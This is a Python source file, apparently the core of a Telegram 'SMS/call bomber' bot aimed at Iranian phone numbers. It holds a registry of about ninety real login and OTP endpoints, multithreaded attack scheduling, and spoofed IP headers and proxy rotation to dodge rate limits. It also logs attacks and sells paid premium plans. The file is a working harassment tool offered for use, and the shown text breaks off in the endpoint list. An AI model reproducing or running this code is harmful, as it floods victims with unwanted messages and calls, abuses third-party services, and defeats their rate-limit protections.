#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ᴘ.ʏ ʙᴏᴍʙᴇʀ — CORE
پیکربندی، ذخیره‌سازی، چرخش آی‌پی، طبقه‌بند دقیق، موتور، زمان‌بندی خورشیدی.
"""

from __future__ import annotations

import logging
import os
import random
import re
import socket
import sqlite3
import threading
import time
import zlib
from collections import deque
from concurrent.futures import ThreadPoolExecutor, wait
from datetime import datetime, timedelta, timezone
from urllib.parse import urlsplit

import requests
from requests.adapters import HTTPAdapter
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

log = logging.getLogger("pybomber")

BRAND = "ᴘ.ʏ ʙᴏᴍʙᴇʀ"
VERSION = "𝟸.𝟶 𝙱𝚎𝚝𝚊"
TEHRAN = timezone(timedelta(hours=3, minutes=30))


def _env(key: str, default: str = "") -> str:
    return (os.getenv(key) or default).strip()


def _int(key: str, default: int) -> int:
    try:
        return int(_env(key, str(default)))
    except ValueError:
        return default


def _bool(key: str, default: bool = False) -> bool:
    return _env(key, "1" if default else "0").lower() in ("1", "true", "yes", "on")


BOT_TOKEN = _env("BOT_TOKEN")
OWNER_IDS = [int(x) for x in re.split(r"[,\s]+", _env("OWNER_IDS")) if x.isdigit()]
FORCE_CHANNELS = [c.lstrip("@") for c in re.split(r"[,\s]+", _env("FORCE_CHANNELS")) if c]

DB_PATH = _env("DB_PATH", "data/pybomber.db")

MIN_DURATION = _int("MIN_DURATION", 5)
MAX_DURATION = _int("MAX_DURATION", 10800)
MAX_COUNT = _int("MAX_COUNT", 5000)
MAX_THREADS = _int("MAX_THREADS", 500)
COOLDOWN = _int("COOLDOWN", 20)
REQUEST_TIMEOUT = _int("REQUEST_TIMEOUT", 5)
API_VARIANTS = _int("API_VARIANTS", 3)
STALL_LIMIT = _int("STALL_LIMIT", 75)
LOG_REQUESTS = _bool("LOG_REQUESTS", False)
FREE_DAILY_QUOTA = _int("FREE_DAILY_QUOTA", 1)

PROXY_LIST = [p.strip() for p in re.split(r"[,\n]+", _env("PROXIES")) if p.strip()]

DURATION_PRESETS = [30, 60, 180, 600, 1800, 5400]
COUNT_PRESETS = [10, 50, 100, 500, 1000]

OK, LIMITED, FAILED = "ok", "limited", "failed"

LEVELS = {
    "special": {"label": "ویژه", "rate": 0.0, "threads": MAX_THREADS},
    "normal": {"label": "معمولی", "rate": 5.0, "threads": 60},
    "weak": {"label": "ضعیف", "rate": 0.2, "threads": 6},
}
LEVEL_ORDER = ["special", "normal", "weak"]

MODES = {"SMS": "sᴍs ʙᴏᴍʙᴇʀ", "CALL": "ᴄᴀʟʟ ʙᴏᴍʙᴇʀ", "NUCLEAR": "sᴍs + ᴄᴀʟʟ ʙᴏᴍʙᴇʀ"}

socket.setdefaulttimeout(REQUEST_TIMEOUT)


# ──────────────────────────── شماره تلفن ────────────────────────────
_PHONE_RE = re.compile(r"^09\d{9}$")


def normalize_phone(raw: str) -> str:
    n = re.sub(r"[\s\-()+.]", "", raw or "")
    if n.startswith("0098"):
        n = n[4:]
    if n.startswith("98") and len(n) == 12:
        n = "0" + n[2:]
    elif n.startswith("9") and len(n) == 10:
        n = "0" + n
    elif n and not n.startswith("0") and len(n) == 10:
        n = "0" + n
    return n


def is_valid_phone(raw: str) -> bool:
    return bool(_PHONE_RE.match(normalize_phone(raw)))


# ─────────────────────────── تاریخ خورشیدی ───────────────────────────
def gregorian_to_jalali(gy: int, gm: int, gd: int):
    g_d_m = [0, 31, 59, 90, 120, 151, 181, 212, 243, 273, 304, 334]
    gy2 = gy + 1 if gm > 2 else gy
    days = (355666 + (365 * gy) + ((gy2 + 3) // 4) - ((gy2 + 99) // 100)
            + ((gy2 + 399) // 400) + gd + g_d_m[gm - 1])
    jy = -1595 + (33 * (days // 12053))
    days %= 12053
    jy += 4 * (days // 1461)
    days %= 1461
    if days > 365:
        jy += (days - 1) // 365
        days = (days - 1) % 365
    if days < 186:
        return jy, 1 + (days // 31), 1 + (days % 31)
    return jy, 7 + ((days - 186) // 30), 1 + ((days - 186) % 30)


def jalali_to_gregorian(jy: int, jm: int, jd: int):
    jy += 1595
    days = -355668 + (365 * jy) + ((jy // 33) * 8) + (((jy % 33) + 3) // 4) + jd
    if jm < 7:
        days += (jm - 1) * 31
    else:
        days += ((jm - 7) * 30) + 186
    gy = 400 * (days // 146097)
    days %= 146097
    if days > 36524:
        days -= 1
        gy += 100 * (days // 36524)
        days %= 36524
        if days >= 365:
            days += 1
    gy += 4 * (days // 1461)
    days %= 1461
    if days > 365:
        gy += (days - 1) // 365
        days = (days - 1) % 365
    gd = days + 1
    leap = 29 if ((gy % 4 == 0 and gy % 100 != 0) or gy % 400 == 0) else 28
    months = [0, 31, leap, 31, 30, 31, 30, 31, 31, 30, 31, 30, 31]
    gm = 0
    while gm < 13 and gd > months[gm]:
        gd -= months[gm]
        gm += 1
    return gy, gm, gd


def today_jalali():
    now = datetime.now(TEHRAN)
    return gregorian_to_jalali(now.year, now.month, now.day)


def jalali_str(offset_days: int = 0) -> str:
    now = datetime.now(TEHRAN) + timedelta(days=offset_days)
    jy, jm, jd = gregorian_to_jalali(now.year, now.month, now.day)
    return f"{jy:04d}/{jm:02d}/{jd:02d}"


def jalali_to_timestamp(jdate: str, hour: int, minute: int) -> int:
    jy, jm, jd = (int(x) for x in jdate.split("/"))
    gy, gm, gd = jalali_to_gregorian(jy, jm, jd)
    dt = datetime(gy, gm, gd, hour, minute, tzinfo=TEHRAN)
    return int(dt.timestamp())


def jalali_pretty(jdate: str) -> str:
    jy, jm, jd = (int(x) for x in jdate.split("/"))
    return f"{jd:02d}/{jm:02d}/{jy}"


# ─────────────────────────── طبقه‌بند پاسخ ───────────────────────────
OK_TOKENS = (
    b'"ok":true', b'"status":true', b'"success":true', b'"result":true',
    b'"error":false', b'"error":null', b'"status":"ok"', b'"status":"success"',
    b'"code":200', b'"code":0', b'"issuccess":true', b'"successful":true',
    b'"sent":true', b'"done":true',
    "موفق".encode(), "ارسال شد".encode(), "کد ارسال".encode(), "کد تایید".encode(),
    "پیامک ارسال".encode(), "کد برای شما".encode(), "رمز".encode(),
)
LIMIT_TOKENS = (
    b'too many', b'too_many', b'toomany', b'rate limit', b'rate_limit', b'ratelimit',
    b'limit exceeded', b'try later', b'try again later', b'429',
    "تعداد درخواست".encode(), "محدود".encode(), "بعدا".encode(),
)
FAIL_TOKENS = (
    b'"ok":false', b'"status":false', b'"success":false', b'"result":false',
    b'"issuccess":false', b'invalid', b'not found', b'notfound', b'captcha',
    b'blocked', b'expired', b'unauthorized', b'forbidden', b'error',
    "نامعتبر".encode(), "خطا".encode(), "اشتباه".encode(), "منقضی".encode(),
    "وجود ندارد".encode(), "ثبت نشده".encode(),
)

FAIL_STATUS = (400, 401, 403, 404, 405, 409, 410, 415, 422, 423, 426)


def classify(status: int, body: bytes) -> str:
    if status == 429:
        return LIMITED
    if status >= 500:
        return FAILED
    if status in FAIL_STATUS:
        if any(t in body for t in LIMIT_TOKENS):
            return LIMITED
        if any(t in body for t in OK_TOKENS):
            return OK
        return FAILED
    if status >= 400:
        return FAILED
    if not body:
        return OK
    if any(t in body for t in LIMIT_TOKENS):
        return LIMITED
    if any(t in body for t in FAIL_TOKENS):
        if any(t in body for t in OK_TOKENS):
            return OK
        return FAILED
    return OK


# ─────────────────────────── چرخش آی‌پی ───────────────────────────
_IP_PREFIXES = ["5", "31", "37", "46", "62", "78", "85", "91", "94", "151", "176",
                "178", "185", "188", "217", "2", "80", "86", "89", "109"]
IP_POOL = [f"{random.choice(_IP_PREFIXES)}.{random.randint(1, 254)}."
           f"{random.randint(0, 255)}.{random.randint(1, 254)}" for _ in range(600)]
_proxy_lock = threading.Lock()
_proxy_cursor = 0


def next_proxy() -> dict | None:
    global _proxy_cursor
    if not PROXY_LIST:
        return None
    with _proxy_lock:
        proxy = PROXY_LIST[_proxy_cursor % len(PROXY_LIST)]
        _proxy_cursor += 1
    return {"http": proxy, "https": proxy}


def spoof_headers() -> dict:
    ip = random.choice(IP_POOL)
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "fa-IR,fa;q=0.9,en;q=0.8",
        "Connection": "keep-alive",
        "Cache-Control": "no-cache",
        "X-Forwarded-For": ip,
        "X-Real-IP": ip,
        "CF-Connecting-IP": ip,
        "Client-IP": ip,
        "True-Client-IP": ip,
        "X-Client-IP": ip,
    }


# ─────────────────────────── لایه ذخیره‌سازی ───────────────────────────
SCHEMA = """
CREATE TABLE IF NOT EXISTS users(
    id INTEGER PRIMARY KEY,
    username TEXT,
    first_name TEXT,
    joined_at INTEGER,
    last_seen INTEGER,
    is_blocked INTEGER DEFAULT 0,
    plan TEXT DEFAULT 'free',
    plan_until INTEGER DEFAULT 0,
    daily_used INTEGER DEFAULT 0,
    daily_date TEXT DEFAULT '',
    total_attacks INTEGER DEFAULT 0,
    total_sent INTEGER DEFAULT 0
);
CREATE TABLE IF NOT EXISTS attacks(
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER,
    target TEXT,
    mode TEXT,
    level TEXT DEFAULT 'weak',
    duration INTEGER,
    sent INTEGER,
    failed INTEGER,
    limited INTEGER DEFAULT 0,
    calls INTEGER,
    started INTEGER,
    ended INTEGER
);
CREATE TABLE IF NOT EXISTS blacklist(
    phone TEXT PRIMARY KEY,
    added_by INTEGER,
    added_at INTEGER,
    reason TEXT
);
CREATE TABLE IF NOT EXISTS api_scores(
    key TEXT PRIMARY KEY,
    score INTEGER DEFAULT 0,
    ok INTEGER DEFAULT 0,
    fail INTEGER DEFAULT 0,
    updated INTEGER
);
CREATE TABLE IF NOT EXISTS jobs(
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER,
    target TEXT,
    mode TEXT,
    level TEXT,
    duration INTEGER,
    amount INTEGER,
    run_at INTEGER,
    status TEXT DEFAULT 'pending'
);
CREATE TABLE IF NOT EXISTS tickets(
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER,
    created INTEGER,
    status TEXT DEFAULT 'open'
);
CREATE TABLE IF NOT EXISTS settings(key TEXT PRIMARY KEY, value TEXT);
CREATE INDEX IF NOT EXISTS ix_attacks_user ON attacks(user_id, id DESC);
CREATE INDEX IF NOT EXISTS ix_jobs_status ON jobs(status, run_at);
"""


class Store:
    def __init__(self, path: str):
        self.path = path
        directory = os.path.dirname(path)
        if directory:
            os.makedirs(directory, exist_ok=True)
        self._local = threading.local()
        self._write_lock = threading.Lock()
        self._bl_lock = threading.Lock()
        self._blacklist: set[str] = set()
        self._init()

    def _conn(self) -> sqlite3.Connection:
        conn = getattr(self._local, "conn", None)
        if conn is None:
            conn = sqlite3.connect(self.path, timeout=30, check_same_thread=False)
            conn.row_factory = sqlite3.Row
            conn.execute("PRAGMA journal_mode=WAL")
            conn.execute("PRAGMA synchronous=NORMAL")
            conn.execute("PRAGMA busy_timeout=30000")
            self._local.conn = conn
        return conn

    def _write(self, sql: str, params=()) -> sqlite3.Cursor:
        with self._write_lock:
            conn = self._conn()
            cur = conn.execute(sql, params)
            conn.commit()
            return cur

    def _init(self) -> None:
        with self._write_lock:
            conn = self._conn()
            conn.executescript(SCHEMA)
            self._migrate(conn)
            conn.commit()
        with self._bl_lock:
            self._blacklist = {
                row["phone"] for row in self._conn().execute("SELECT phone FROM blacklist")
            }

    @staticmethod
    def _migrate(conn: sqlite3.Connection) -> None:
        cols = {r["name"] for r in conn.execute("PRAGMA table_info(users)")}
        for name, ddl in (
            ("plan", "ALTER TABLE users ADD COLUMN plan TEXT DEFAULT 'free'"),
            ("plan_until", "ALTER TABLE users ADD COLUMN plan_until INTEGER DEFAULT 0"),
            ("daily_used", "ALTER TABLE users ADD COLUMN daily_used INTEGER DEFAULT 0"),
            ("daily_date", "ALTER TABLE users ADD COLUMN daily_date TEXT DEFAULT ''"),
        ):
            if name not in cols:
                conn.execute(ddl)
        acols = {r["name"] for r in conn.execute("PRAGMA table_info(attacks)")}
        if "limited" not in acols:
            conn.execute("ALTER TABLE attacks ADD COLUMN limited INTEGER DEFAULT 0")
        if "level" not in acols:
            conn.execute("ALTER TABLE attacks ADD COLUMN level TEXT DEFAULT 'weak'")

    # کاربران
    def touch_user(self, uid: int, username: str, first_name: str) -> None:
        now = int(time.time())
        self._write(
            """INSERT INTO users(id, username, first_name, joined_at, last_seen)
               VALUES(?,?,?,?,?)
               ON CONFLICT(id) DO UPDATE SET
                   username=excluded.username,
                   first_name=excluded.first_name,
                   last_seen=excluded.last_seen""",
            (uid, username or "", first_name or "", now, now),
        )

    def get_user(self, uid: int):
        row = self._conn().execute("SELECT * FROM users WHERE id=?", (uid,)).fetchone()
        return dict(row) if row else None

    def set_blocked(self, uid: int, blocked: bool) -> None:
        self._write("UPDATE users SET is_blocked=? WHERE id=?", (1 if blocked else 0, uid))

    def all_users(self):
        return [dict(r) for r in self._conn().execute("SELECT * FROM users ORDER BY joined_at DESC")]

    # اشتراک
    def plan_of(self, uid: int) -> str:
        user = self.get_user(uid)
        if not user or user.get("plan") != "premium":
            return "free"
        until = user.get("plan_until") or 0
        if until == 0 or until > int(time.time()):
            return "premium"
        return "free"

    def plan_until(self, uid: int) -> int:
        user = self.get_user(uid) or {}
        return user.get("plan_until") or 0

    def set_plan(self, uid: int, days: int = 0) -> None:
        until = 0 if days <= 0 else int(time.time()) + days * 86400
        self._write("UPDATE users SET plan='premium', plan_until=? WHERE id=?", (until, uid))

    def revoke_plan(self, uid: int) -> None:
        self._write("UPDATE users SET plan='free', plan_until=0 WHERE id=?", (uid,))

    def quota_left(self, uid: int) -> int | None:
        if self.plan_of(uid) == "premium":
            return None
        user = self.get_user(uid) or {}
        today = time.strftime("%Y-%m-%d")
        used = user.get("daily_used", 0) if user.get("daily_date") == today else 0
        return max(0, FREE_DAILY_QUOTA - used)

    def consume_quota(self, uid: int) -> None:
        if self.plan_of(uid) == "premium":
            return
        today = time.strftime("%Y-%m-%d")
        user = self.get_user(uid) or {}
        if user.get("daily_date") != today:
            self._write("UPDATE users SET daily_date=?, daily_used=1 WHERE id=?", (today, uid))
        else:
            self._write("UPDATE users SET daily_used=daily_used+1 WHERE id=?", (uid,))

    # حملات
    def log_attack(self, uid, target, mode, level, duration, sent, failed, limited, calls) -> None:
        now = int(time.time())
        self._write(
            """INSERT INTO attacks(user_id, target, mode, level, duration, sent, failed, limited, calls, started, ended)
               VALUES(?,?,?,?,?,?,?,?,?,?,?)""",
            (uid, target, mode, level, duration, sent, failed, limited, calls, now - duration, now),
        )
        self._write(
            "UPDATE users SET total_attacks=total_attacks+1, total_sent=total_sent+? WHERE id=?",
            (sent, uid),
        )

    def user_attacks(self, uid: int, limit: int = 8):
        return [
            dict(r)
            for r in self._conn().execute(
                "SELECT * FROM attacks WHERE user_id=? ORDER BY id DESC LIMIT ?", (uid, limit)
            )
        ]

    def totals(self) -> dict:
        row = self._conn().execute(
            """SELECT (SELECT COUNT(*) FROM users) AS users,
                      (SELECT COUNT(*) FROM attacks) AS attacks,
                      (SELECT COALESCE(SUM(sent),0) FROM attacks) AS sent,
                      (SELECT COALESCE(SUM(failed),0) FROM attacks) AS failed,
                      (SELECT COUNT(*) FROM attacks WHERE mode='CALL') AS calls,
                      (SELECT COUNT(*) FROM users WHERE plan='premium') AS premium,
                      (SELECT COUNT(*) FROM tickets WHERE status='open') AS tickets"""
        ).fetchone()
        return {**dict(row), "blacklist": self.blacklist_size()}

    # بلک‌لیست
    def blacklist_size(self) -> int:
        with self._bl_lock:
            return len(self._blacklist)

    def is_blacklisted(self, phone: str) -> bool:
        with self._bl_lock:
            return normalize_phone(phone) in self._blacklist

    def blacklist_add(self, phone: str, by: int, reason: str = "") -> str:
        p = normalize_phone(phone)
        self._write(
            "INSERT OR REPLACE INTO blacklist(phone, added_by, added_at, reason) VALUES(?,?,?,?)",
            (p, by, int(time.time()), reason),
        )
        with self._bl_lock:
            self._blacklist.add(p)
        return p

    def blacklist_remove(self, phone: str) -> bool:
        p = normalize_phone(phone)
        cur = self._write("DELETE FROM blacklist WHERE phone=?", (p,))
        removed = cur.rowcount > 0
        with self._bl_lock:
            self._blacklist.discard(p)
        return removed

    def blacklist_list(self, limit: int = 40):
        return [
            dict(r)
            for r in self._conn().execute(
                "SELECT * FROM blacklist ORDER BY added_at DESC LIMIT ?", (limit,)
            )
        ]

    # امتیاز
    def load_scores(self) -> dict[str, int]:
        try:
            rows = self._conn().execute("SELECT key, score FROM api_scores").fetchall()
            return {r["key"]: r["score"] for r in rows}
        except sqlite3.Error:
            return {}

    def save_scores(self, scores: dict[str, int]) -> None:
        if not scores:
            return
        now = int(time.time())
        with self._write_lock:
            conn = self._conn()
            conn.executemany(
                """INSERT INTO api_scores(key, score, updated) VALUES(?,?,?)
                   ON CONFLICT(key) DO UPDATE SET score=excluded.score, updated=excluded.updated""",
                [(k, v, now) for k, v in scores.items()],
            )
            conn.commit()

    def top_endpoints(self, limit: int = 10, best: bool = True):
        order = "DESC" if best else "ASC"
        return [
            dict(r)
            for r in self._conn().execute(
                f"SELECT key, score, ok, fail FROM api_scores ORDER BY score {order} LIMIT ?",
                (limit,),
            )
        ]

    # تنظیمات
    def get_setting(self, key: str, default: str = "0") -> str:
        row = self._conn().execute("SELECT value FROM settings WHERE key=?", (key,)).fetchone()
        return row["value"] if row else default

    def set_setting(self, key: str, value) -> None:
        self._write("INSERT OR REPLACE INTO settings(key, value) VALUES(?,?)", (key, str(value)))

    # زمان‌بندی
    def add_job(self, uid, target, mode, level, duration, amount, run_at) -> int:
        cur = self._write(
            """INSERT INTO jobs(user_id, target, mode, level, duration, amount, run_at)
               VALUES(?,?,?,?,?,?,?)""",
            (uid, target, mode, level, duration, amount, run_at),
        )
        return cur.lastrowid

    def due_jobs(self):
        return [
            dict(r)
            for r in self._conn().execute(
                "SELECT * FROM jobs WHERE status='pending' AND run_at<=?", (int(time.time()),)
            )
        ]

    def job_status(self, job_id: int, status: str) -> None:
        self._write("UPDATE jobs SET status=? WHERE id=?", (status, job_id))

    def user_jobs(self, uid: int, limit: int = 5):
        return [
            dict(r)
            for r in self._conn().execute(
                "SELECT * FROM jobs WHERE user_id=? ORDER BY id DESC LIMIT ?", (uid, limit)
            )
        ]

    # تیکت
    def new_ticket(self, uid: int) -> int:
        cur = self._write("INSERT INTO tickets(user_id, created) VALUES(?,?)", (uid, int(time.time())))
        return cur.lastrowid

    def ticket_owner(self, ticket_id: int) -> int | None:
        row = self._conn().execute("SELECT user_id FROM tickets WHERE id=?", (ticket_id,)).fetchone()
        return row["user_id"] if row else None

    def close_ticket(self, ticket_id: int) -> None:
        self._write("UPDATE tickets SET status='closed' WHERE id=?", (ticket_id,))


store = Store(DB_PATH)


# ─────────────────────────── رجیستری سرویس‌ها ───────────────────────────
def _a(name, url, method="POST", *, payload=None, data=None, params=None, call=False):
    if payload is not None:
        kind, body = "json", payload
    elif data is not None:
        kind, body = "form", data
    else:
        kind, body = "params", None
    return {
        "key": f"{method}:{zlib.crc32(url.encode()):08x}",
        "name": name, "url": url, "method": method, "kind": kind,
        "body": body if body is not None else {}, "params": params or {}, "call": call,
    }


BASE_APIS = [
    _a("Snapp", "https://app.snapp.taxi/api/api-passenger-oauth/v3/mutotp", payload={"cellphone": "{phone}"}),
    _a("Snapp V2", "https://app.snapp.taxi/api/api-passenger-oauth/v2/otp", payload={"cellphone": "{phone_full}"}),
    _a("Tap30", "https://tap33.me/api/v2/user", payload={"credential": {"phoneNumber": "{phone_zero}", "role": "PASSENGER"}}),
    _a("Divar", "https://api.divar.ir/v5/auth/authenticate", payload={"phone": "{phone}"}),
    _a("SnappFood", "https://snappfood.ir/mobile/v2/user/loginMobileWithNoPass", payload={"cellphone": "{phone_zero}", "client": "PWA"}),
    _a("Torob", "https://api.torob.com/a/phone/send-pin/", "GET", params={"phone_number": "{phone_zero}"}),
    _a("Gap", "https://core.gap.im/v1/user/add.json", "GET", params={"mobile": "{phone_full}"}),
    _a("Sheypoor", "https://www.sheypoor.com/auth", data={"username": "{phone_zero}"}),
    _a("AliBaba", "https://ws.alibaba.ir/api/v3/account/mobile/otp", payload={"phoneNumber": "{phone_zero}"}),
    _a("Snapp Market", "https://api.snapp.market/mart/v1/user/loginMobileWithNoPass", params={"cellphone": "{phone_zero}"}),
    _a("GapFilm", "https://core.gapfilm.ir/api/v3.1/Account/Login", payload={"Type": 3, "Username": "{phone}", "SourceChannel": "GF_WebSite"}),
    _a("FilmNet", "https://api-v2.filmnet.ir/access-token/users/{phone_full}/otp", "GET"),
    _a("DrDr", "https://drdr.ir/api/registerEnrollment/sendDisposableCode", params={"phoneNumber": "{phone_full}", "userType": "PATIENT"}),
    _a("Banimode", "https://mobapi.banimode.com/api/v2/auth/request", payload={"phone": "{phone_zero}"}),
    _a("BaSalam", "https://api.basalam.com/user", payload={"variables": {"mobile": "{phone_zero}"}, "query": "mutation verificationCodeRequest($mobile: MobileScalar!) { mobileVerificationCodeRequest(mobile: $mobile) { success } }"}),
    _a("Nobat.ir", "https://nobat.ir/api/public/patient/login/phone", data={"mobile": "{phone_zero}"}),
    _a("Alopeyk", "https://api.alopeyk.com/api/v2/login?platform=pwa", payload={"type": "CUSTOMER", "phone": "{phone}"}),
    _a("ShahrFarsh", "https://shahrfarsh.com/Account/Login", data={"phoneNumber": "{phone_zero}"}),
    _a("DigiStyle", "https://www.digistyle.com/users/login-register/", data={"loginRegister[email_phone]": "{phone_zero}"}),
    _a("Snapp Express", "https://api.snapp.express/mobile/v4/user/loginMobileWithNoPass", data={"cellphone": "{phone_zero}"}),
    _a("Azki", "https://www.azki.com/api/vehicleorder/v2/app/auth/check-login-availability/", payload={"phoneNumber": "{phone_zero}"}),
    _a("Digikala Jet", "https://api.digikalajet.ir/user/login-register/", payload={"phone": "{phone_zero}"}),
    _a("Snapp Drivers", "https://digitalsignup.snapp.ir/ds3/api/v3/otp", payload={"cellphone": "{phone_zero}"}),
    _a("Ostadkar", "https://api.ostadkr.com/login", payload={"mobile": "{phone_zero}"}),
    _a("Miare", "https://www.miare.ir/api/otp/driver/request/", payload={"phone_number": "{phone_zero}"}),
    _a("Tapsi Drivers", "https://api.tapsi.ir/api/v2.2/user", payload={"credential": {"phoneNumber": "{phone_zero}", "role": "DRIVER"}, "otpOption": "SMS"}),
    _a("Taaghche", "https://gw.taaghche.com/v4/site/auth/login", payload={"contact": "{phone_zero}", "forceOtp": False}),
    _a("Mobit", "https://api.mobit.ir/api/web/v8/register/register", payload={"number": "{phone_zero}"}),
    _a("Jabama", "https://taraazws.jabama.com/api/v4/account/send-code", payload={"mobile": "{phone_zero}"}),
    _a("Ghabzino", "https://application2.billingsystem.ayantech.ir/WebServices/Core.svc/requestActivationCode", payload={"Parameters": {"ApplicationType": "Web", "MobileNumber": "{phone_zero}"}}),
    _a("Komodaa", "https://api.komodaa.com/api/v2.6/loginRC/request", payload={"phone_number": "{phone_zero}"}),
    _a("Bargh-e Man", "https://uiapi2.saapa.ir/api/otp/sendCode", payload={"mobile": "{phone_zero}", "from_meter_buy": False}),
    _a("Vandar", "https://api.vandar.io/account/v1/check/mobile", payload={"mobile": "{phone_zero}"}),
    _a("Pinorest", "https://api.pinorest.com/frontend/auth/login/mobile", payload={"mobile": "{phone_zero}"}),
    _a("Tetherland", "https://service.tetherland.com/api/v5/login-register", payload={"mobile": "{phone_zero}"}),
    _a("DrNext", "https://cyclops.drnext.ir/v1/patients/auth/send-verification-token", payload={"source": "besina", "mobile": "{phone_zero}"}),
    _a("Classino", "https://student.classino.com/otp/v1/api/login", payload={"mobile": "{phone_zero}"}),
    _a("Behtarino", "https://bck.behtarino.com/api/v1/users/jwt_phone_verification/", payload={"phone": "{phone_zero}"}),
    _a("Bit24", "https://bit24.cash/auth/bit24/api/v3/auth/check-mobile", payload={"mobile": "{phone_zero}", "contry_code": "98"}),
    _a("Doctoreto", "https://api.doctoreto.com/api/web/patient/v1/accounts/register", "GET", params={"mobile": "{phone}", "country_id": 205}),
    _a("Okala", "https://api-react.okala.com/C/CustomerAccount/OTPRegister", payload={"mobile": "{phone_zero}", "deviceTypeCode": 0, "confirmTerms": True, "notRobot": False}),
    _a("Beroozmarket", "https://api.beroozmart.com/api/pub/account/send-otp", payload={"mobile": "{phone_zero}", "sendViaSms": True}),
    _a("Itoll", "https://app.itoll.com/api/v1/auth/login", payload={"mobile": "{phone_zero}"}),
    _a("Pinket", "https://pinket.com/api/cu/v2/phone-verification", payload={"phoneNumber": "{phone_zero}"}),
    _a("Football360", "https://football360.ir/api/auth/verify-phone/", payload={"phone_number": "{phone_full}"}),
    _a("MrBilit", "https://auth.mrbilit.com/api/login/exists/v2", "GET", params={"mobileOrEmail": "{phone_zero}", "source": 2, "sendTokenIfNot": "true"}),
    _a("HamrahMechanic", "https://www.hamrah-mechanic.com/api/v1/membership/otp", payload={"PhoneNumber": "{phone_zero}"}),
    _a("Lendo", "https://api.lendo.ir/api/customer/auth/send-otp", payload={"mobile": "{phone_zero}"}),
    _a("Fidibo", "https://fidibo.com/user/login-by-sms", data="mobile_number={phone}&country_code=ir"),
    _a("Khodro45", "https://khodro45.com/api/v1/customers/otp/", payload={"mobile": "{phone_zero}"}),
    _a("Pateh", "https://api.pateh.com/api/v1/LoginOrRegister", payload={"mobile": "{phone_zero}"}),
    _a("Ketabchi", "https://ketabchi.com/api/v1/auth/requestVerificationCode", payload={"auth": {"phoneNumber": "{phone_zero}"}}),
    _a("RayanErtebat", "https://pay.rayanertebat.ir/api/User/Otp", payload={"mobileNo": "{phone_zero}"}),
    _a("Bimito", "https://bimito.com/api/vehicleorder/v2/app/auth/login-with-verify-code", payload={"phoneNumber": "{phone_zero}", "isResend": False}),
    _a("Pindo", "https://api.pindo.ir/v1/user/login-register/", payload={"phone": "{phone_zero}"}),
    _a("Delino", "https://www.delino.com/user/register", payload={"mobile": "{phone_zero}"}),
    _a("Zoodex", "https://admin.zoodex.ir/api/v1/login/check", payload={"mobile": "{phone_zero}"}),
    _a("Kukala", "https://api.kukala.ir/api/user/Otp", payload={"phoneNumber": "{phone_zero}"}),
    _a("Baskool", "https://www.buskool.com/send_verification_code", payload={"phone": "{phone_zero}"}),
    _a("3tex", "https://3tex.io/api/1/users/validation/mobile", payload={"receptorPhone": "{phone_zero}"}),
    _a("DeniizShop", "https://deniizshop.com/api/v1/sessions/login_request", payload={"mobile_number": "{phone_zero}"}),
    _a("Flightio", "https://flightio.com/bff/Authentication/CheckUserKey", payload={"userKey": "{phone_zero}"}),
    _a("AbanTether", "https://abantether.com/users/register/phone/send/", payload={"phoneNumber": "{phone_zero}"}),
    _a("Pooleno", "https://api.pooleno.ir/v1/auth/check-mobile", payload={"mobile": "{phone_zero}"}),
    _a("WideApp", "https://agent.wide-app.ir/auth/token", payload={"grant_type": "otp", "client_id": "62b30c4af53e3b0cf100a4a0", "phone": "{phone_zero}"}),
    _a("BitBarg", "https://api.bitbarg.com/api/v1/authentication/registerOrLogin", payload={"phone": "{phone_zero}"}),
    _a("BahramShop", "https://api.bahramshop.ir/api/user/validate/username", payload={"username": "{phone_zero}"}),
    _a("Chamedoon", "https://chamedoon.com/api/v1/membership/guest/request_mobile_verification", payload={"mobile": "{phone_zero}"}),
    _a("Kilid", "https://server.kilid.com/global_auth_api/v1.0/authenticate/login/realm/otp/start?realm=PORTAL", payload={"mobile": "{phone_zero}"}),
    _a("Otaghak", "https://core.otaghak.com/odata/Otaghak/Users/SendVerificationCode", payload={"userName": "{phone_zero}"}),
    _a("Shab", "https://www.shab.ir/api/fa/sandbox/v_1_4/auth/enter-mobile", payload={"mobile": "{phone_zero}"}),
    _a("Raybit", "https://api.raybit.net:3111/api/v1/authentication/register/mobile", payload={"mobile": "{phone_zero}"}),
    _a("FarviShop", "https://farvi.shop/api/v1/sessions/login_request", payload={"mobile_phone": "{phone_zero}"}),
    _a("Namava", "https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request", payload={"UserName": "{phone_zero}"}),
    _a("a4baz", "https://a4baz.com/api/web/login", payload={"cellphone": "{phone_zero}"}),
    _a("AnarGift", "https://api.anargift.com/api/people/auth", payload={"user": "{phone_zero}"}),
    _a("Simkhan", "https://www.simkhanapi.ir/api/users/registerV2", payload={"mobileNumber": "{phone_zero}"}),
    _a("SibIrani", "https://sandbox.sibirani.ir/api/v1/user/invite", payload={"username": "{phone_zero}"}),
    _a("HyperJan", "https://shop.hyperjan.ir/api/users/manage", payload={"mobile": "{phone_zero}"}),
    _a("Digikala", "https://api.digikala.com/v1/user/authenticate/", payload={"username": "{phone_zero}"}),
    _a("HiWord", "https://hiword.ir/wp-json/otp-login/v1/login", payload={"identifier": "{phone_zero}"}),
    _a("Tikban", "https://tikban.com/Account/LoginAndRegister", payload={"cellPhone": "{phone_zero}"}),
    _a("Dicardo", "https://dicardo.com/main/sendsms", payload={"phone": "{phone_zero}"}),
    _a("Khanoumi", "https://www.khanoumi.com/accounts/sendotp", payload={"mobile": "{phone_zero}"}),
    _a("RojaShop", "https://rojashop.com/api/auth/sendOtp", payload={"mobile": "{phone_zero}"}),
    _a("Dadpardaz", "https://dadpardaz.com/advice/getLoginConfirmationCode", payload={"mobile": "{phone_zero}"}),
    _a("Rokla", "https://api.rokla.ir/api/request/otp", payload={"mobile": "{phone_zero}"}),
    _a("Pezeshket", "https://api.pezeshket.com/core/v1/auth/requestCode", payload={"mobileNumber": "{phone_zero}"}),
    _a("Virgool", "https://virgool.io/api/v1.4/auth/verify", payload={"method": "phone", "identifier": "{phone_zero}"}),
    _a("Timcheh", "https://api.timcheh.com/auth/otp/send", payload={"mobile": "{phone_zero}"}),
